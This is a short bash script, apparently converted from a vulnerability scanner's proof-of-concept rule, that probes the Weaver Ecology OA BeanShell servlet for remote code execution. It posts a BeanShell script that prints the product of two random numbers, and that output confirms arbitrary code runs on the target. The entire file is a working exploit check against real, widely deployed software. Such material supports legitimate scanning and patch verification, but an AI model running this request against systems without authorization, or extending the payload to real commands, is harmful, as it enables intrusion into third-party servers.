#!/bin/bash
# Converted from pocs\ecology-javabeanshell-rce.yml

r1=$(( $RANDOM % (44800 - 40000) + 40000 ))
r2=$(( $RANDOM % (44800 - 40000) + 40000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/weaver/bsh.servlet.BshServlet" "bsh.script=print%28$r1*$r2%29&bsh.servlet.captureOutErr=true&bsh.servlet.output=raw"
